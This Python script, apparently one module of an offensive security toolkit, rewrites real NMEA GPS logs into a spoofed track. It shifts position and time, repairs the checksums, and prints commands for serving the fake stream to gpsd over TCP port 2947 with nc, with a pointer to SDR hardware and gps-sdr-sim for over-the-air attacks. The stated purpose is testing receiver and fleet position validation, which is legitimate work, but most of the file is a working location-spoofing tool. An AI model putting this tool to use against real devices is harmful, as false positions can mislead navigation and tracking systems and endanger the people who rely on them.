#!/usr/bin/env python3
"""offensive-gps-gnss-spoofing - parse NMEA, build a spoofed track, feed gpsd.

Reads real NMEA output, shifts position/time consistently, fixes checksums, and
writes a log that gpsd accepts on TCP 2947. Useful for testing a receiver or a
fleet device's position validation.
"""
import argparse
import os
import sys
from datetime import datetime, timedelta

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log


def checksum(sentence):
    body = sentence.strip()[1:]
    value = 0
    for ch in body:
        value ^= ord(ch)
    return f"{value:02X}"


def fix_sentence(sentence):
    if not sentence.startswith("$"):
        return sentence
    body = sentence.strip().split("*")[0]
    return f"{body}*{checksum(body)}"


def parse_gga(line):
    parts = line.split(",")
    if not line.startswith("$GPGGA") or len(parts) < 10:
        return None
    try:
        lat = float(parts[2][:2]) + float(parts[2][2:]) / 60 if parts[2] else 0
        lon = float(parts[4][:3]) + float(parts[4][3:]) / 60 if parts[4] else 0
        if parts[3] == "S":
            lat = -lat
        if parts[5] == "W":
            lon = -lon
        return {"time": parts[1], "lat": lat, "lon": lon, "sats": parts[7],
                "alt": parts[9]}
    except Exception:
        return None


def deg_to_nmea(lat, lon):
    latd = int(abs(lat))
    latm = (abs(lat) - latd) * 60
    lond = int(abs(lon))
    lonm = (abs(lon) - lond) * 60
    return (f"{latd:02d}{latm:07.4f}", "N" if lat >= 0 else "S",
            f"{lond:03d}{lonm:07.4f}", "E" if lon >= 0 else "W")


def rebuild_gga(orig, lat, lon, hhmmss):
    parts = orig.strip().split(",")
    lat_s, ns, lon_s, ew = deg_to_nmea(lat, lon)
    parts[1] = hhmmss
    parts[2], parts[3] = lat_s, ns
    parts[4], parts[5] = lon_s, ew
    return fix_sentence(",".join(parts))


def run(a):
    log.banner("gnss spoofing")
    if not a.input or not os.path.isfile(a.input):
        log.err("--input file NMEA/log gpsd")
        return 1
    lines = open(a.input, encoding="utf-8", errors="ignore").read().splitlines()
    out, moved = [], 0
    for line in lines:
        parsed = parse_gga(line)
        if not parsed:
            out.append(fix_sentence(line))
            continue
        lat = parsed["lat"] + a.lat_offset
        lon = parsed["lon"] + a.lon_offset
        stamp = parsed["time"]
        if a.time_offset and len(stamp) == 6:
            t = datetime.strptime(stamp, "%H%M%S") + timedelta(seconds=a.time_offset)
            stamp = t.strftime("%H%M%S")
        out.append(rebuild_gga(line, lat, lon, stamp))
        moved += 1

    if a.out:
        open(a.out, "w").write("\n".join(out) + "\n")
        log.ok(f"{moved} kalimat GGA dipindah, checksum diperbaiki -> {a.out}")
    else:
        print("\n".join(out[:10]))

    log.ok(f"offset lat={a.lat_offset} lon={a.lon_offset} time={a.time_offset}s")
    log.info("feed ke gpsd:")
    log.raw("    sudo gpsd -N -D 3 /dev/ttyUSB0        # atau langsung file")
    log.raw(f"    nc -l 2947 < {a.out or 'spoofed.nmea'}   # gpsd sebagai client")
    log.info("receiver asli butuh SDR (HackRF/BladeRF) + gps-sdr-sim; "
             "modul ini hanya menyiapkan stream NMEA yang valid")
    if a.evidence:
        log.evidence(a.evidence, "gnss.jsonl",
                     {"input": a.input, "moved": moved,
                      "lat": a.lat_offset, "lon": a.lon_offset})
    return 0


def add_args(p):
    p.add_argument("--input", default="")
    p.add_argument("--out", default="")
    p.add_argument("--lat-offset", type=float, default=0.0)
    p.add_argument("--lon-offset", type=float, default=0.0)
    p.add_argument("--time-offset", type=int, default=0)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_gnss", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
